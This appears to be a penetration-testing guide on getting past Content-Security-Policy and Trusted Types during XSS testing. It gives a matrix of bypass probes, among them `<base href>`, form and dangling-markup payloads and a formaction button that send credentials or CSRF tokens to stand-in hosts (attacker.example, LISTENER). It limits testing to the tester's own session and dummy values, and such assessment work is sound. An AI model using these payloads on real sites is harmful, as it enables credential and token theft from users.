# XSS — CSP and Trusted Types Evaluation Matrix

Use when an injection point exists but a `Content-Security-Policy` stands in the way (reflected, stored or DOM XSS). Report-framing of the CSP weakness: `skill_ref('web-config', 'csp-cache')`. Google's CSP Evaluator for a quick static pass.

## Step 1 — Collect the *effective* policy for the exact response

1. Fetch the **injectable response itself** (not `/`), with and without session: CSP is per-response, and error pages, redirects, static files, framed responses and API-served HTML often lack it.
2. Gather every `Content-Security-Policy` header and `<meta http-equiv="Content-Security-Policy">`. Every enforced policy must be satisfied; `Content-Security-Policy-Report-Only` does not block anything. A meta policy only affects content parsed **after** it and cannot carry `frame-ancestors`, `report-uri` or `sandbox`.
3. Resolve fallbacks: `script-src-elem`/`script-src-attr` → `script-src` → `default-src`. `style-src-elem/attr` likewise. `unsafe-inline` is ignored for a directive that also has a nonce or hash (or `'strict-dynamic'` for scripts).
4. Run the matrix below top to bottom; stop at the first row that gives execution and record which row.

## Step 2 — Matrix

| Policy feature | Probe | What it gives |
|---|---|---|
| No CSP on this response / on a sibling route | find a response of the same origin without CSP that reflects (error, `/robots`-style, legacy path) | full XSS there; if the same origin holds the session, equals full XSS |
| A directive value built from your input (`report-uri /report?token=<param>`; change the parameter and reread the header) | `;script-src-elem 'unsafe-inline'` in that parameter, then an inline `<script>` | a directive of your own: one the policy does not name yet counts, and `script-src-elem` overrides `script-src` for `<script>` (not for handlers), even a `script-src` with a nonce. Of a repeated directive the first wins: `;script-src 'unsafe-inline'` works only where your input lands ahead of the policy's own `script-src` |
| `script-src 'unsafe-inline'` with no nonce/hash/strict-dynamic | `<img src=x onerror=print()>` (needs `script-src-attr` also allowing inline) | inline handlers/scripts run |
| `unsafe-eval` | find an `eval`/`Function`/`setTimeout(string)` sink or a gadget library (AngularJS, Vue template compiler) | string-to-code from data you control |
| Allow-listed host with JSONP / open callback | `<script src="https://allowed.example/x?callback=print"></script>` | executes allowed-origin-served attacker-chosen function name; check `X-Content-Type-Options` and callback charset |
| Allow-listed host that serves **user-influenced JS** (upload, gist-style, CDN that mirrors npm/GitHub, `*.s3.amazonaws.com`, `*.appspot.com`, `*.azurewebsites.net` wildcards) | host a harmless marker script there under an owned account | script from an origin you can publish to |
| Allow-listed CDN with **script gadgets** (AngularJS 1.x, Vue, Alpine, jQuery selector-evaluation, Knockout, Closure, Polymer) | libraries on `cdnjs.cloudflare.com`, `ajax.googleapis.com`, `unpkg.com` | markup-only injection becomes code (e.g. AngularJS `ng-app` expression sandbox-less templates); needs the matching library hosted on the allowed origin |
| `script-src 'self'` | does any same-origin route reflect attacker bytes as JS (JSONP, `/api?callback=`, a reflected error with `Content-Type: application/javascript`, uploaded `.js`/polyglot)? | same-origin script |
| Nonce | is the nonce **per response and unpredictable**? Reused across requests/users (cached page), reflected in an attribute you control, or injected into an element you can reopen (`<script nonce=…>` followed by your markup)? | nonce reuse = reusable nonce-bearing script; use only against your own session and fixtures |
| `'strict-dynamic'` | a trusted script creates scripts from data (`script.src = param`, `document.write`, `import(param)`), or `<base>` is unrestricted so a relative `<script src>` already carrying a nonce resolves to your host | trust propagates to scripts a trusted loader creates |
| `base-uri` missing/`*` and page has relative script URLs | `<base href="https://attacker.example/">` | relative `<script src="app.js">` loads from your origin |
| `object-src` missing (and no `default-src`) | `<object data="data:text/html,…">`/`<embed>` — browser-matrix dependent | plugin/HTML object path where still honoured |
| `data:`/`blob:`/`filesystem:` or `*` in `script-src` | `<script src="data:,print()">` | direct |
| `form-action` missing | injected `<form action="https://attacker.example">` collects what the user types/auto-fills | credential exfiltration, no script needed (`'self'`: see below) |
| `connect-src`/`img-src`/`default-src` open | a CSP-blocked script can still exfiltrate through `img`/`fetch` from any allowed script | exfiltration path |
| `style-src 'unsafe-inline'` | injected CSS exfiltration (attribute selectors) | `skill_ref('web-client-side', 'xss-html-css')` |
| Dangling markup (`<img src='https://attacker.example/?` swallowing the page) | HTML injection with CSP blocking script | token/nonce/CSRF value exfil; modern Chrome blocks newlines/`<` in URLs of this shape, so confirm per browser |
| `frame-ancestors` missing | clickjacking, not XSS | `skill_ref('web-client-side', 'framing-leaks')` |
| `sandbox` directive, `require-sri-for`, `upgrade-insecure-requests` | read for side effects only (sandbox without `allow-scripts` blocks all script) | context |

### `form-action 'self'` still leaks what a form collects

**Assumption:** no script and forms pinned to the origin mean injected HTML cannot send data out. A form without `action` submits to the current page, the next load reflects a second stage, and CSP does not restrict navigation such as meta refresh.
**Signal:** HTML injection on a page where someone types credentials or personal data; `form-action` is `'self'` or absent (it does not fall back to `default-src`); a parameter is reflected as markup.
**Test** (dummy values, your own session), URL-encoded into reflected parameter `p`:
```html
<form><input name=username><input type=password name=password>
<textarea name=p><meta name=referrer content=unsafe-url><meta http-equiv=refresh content="0;url=https://LISTENER/"></textarea>
<button>Continue</button></form>
```
Submitting puts the fields and `p` in the query; the reflected `p` then sends that whole URL as `Referer`.
**Proof:** the listener's `Referer` holds the dummy values.
**Not it:** `form-action 'none'`; an external `action` being blocked proves nothing either way; a `Referer` that arrives without the query.
**Siblings:** dangling markup, `<base href>`, and allow-listed hosts that serve JSONP or framework gadgets (matrix above; check the host against cspbypass.com and every enforced policy).

### An injected button sends a form that is already there

**Assumption:** a form's own `action` and `method` decide where its hidden fields go. A button's `formaction` and `formmethod` override both.
**Signal:** HTML injection inside, or on the same page as, a form holding a CSRF token or personal data; script blocked; no `form-action` directive.
**Test:** in your own session, `<button formaction="https://LISTENER/" formmethod="get">Continue</button>` inside the form, or anywhere with `form="FORM-ID"`; click it.
**Proof:** the listener's query string holds the token and the fields. The token then carries a forged request: show that on your own account (`skill_ref('web-session', 'csrf-puzzling')`).
**Not it:** `form-action 'self'` or `'none'`, which stops the external target.
**Siblings:** `formaction` naming another same-origin route, which runs a different action with the same fields.

## Step 3 — Trusted Types

`require-trusted-types-for 'script'` makes DOM string sinks (`innerHTML`, `eval`, `script.src`, `document.write`) throw unless a Trusted Types policy created the value. Check:

- the `trusted-types` allow-list of policy names; `'allow-duplicates'` and a `default` policy (a `default` policy that returns its input unchanged — or sanitizes weakly — voids enforcement);
- a policy with a passthrough (`createHTML: s => s`) or a gadget that feeds attacker data into a trusted policy;
- sinks that Trusted Types does not cover (navigation to `javascript:` through `location`, `<a href>`, server-rendered inline handlers) and browsers without support (test Firefox/Safari; record the browser tested);
- an enforcement-only-in-meta or Report-Only deployment.

## Step 4 — Interpret honestly

- XSS exists but CSP blocked execution: the finding is **"HTML/XSS injection, execution blocked by CSP"** with the CSP row that held; the injection is still reportable because CSP is defense in depth. Before writing that the policy stops the impact, try the scriptless routes (form, dangling markup, CSS).
- XSS executes because of a CSP row: report the injection and the CSP weakness separately (different fixes).
- Stored/second-order contexts: evaluate CSP on the response that **renders** the stored value (admin panel, email viewer), not the page where you saved it.
- Never test a CSP bypass by leaving a persistent hook for other users; the gate rules in `stored.md` apply.

## Completion

For each enforced policy: the effective directives for the vulnerable response, the matrix rows tried with result, the final working or failing row, the browser and version, and the negative control (same payload without the bypass element is blocked, with the violation visible in the console / a `securitypolicyviolation` event).
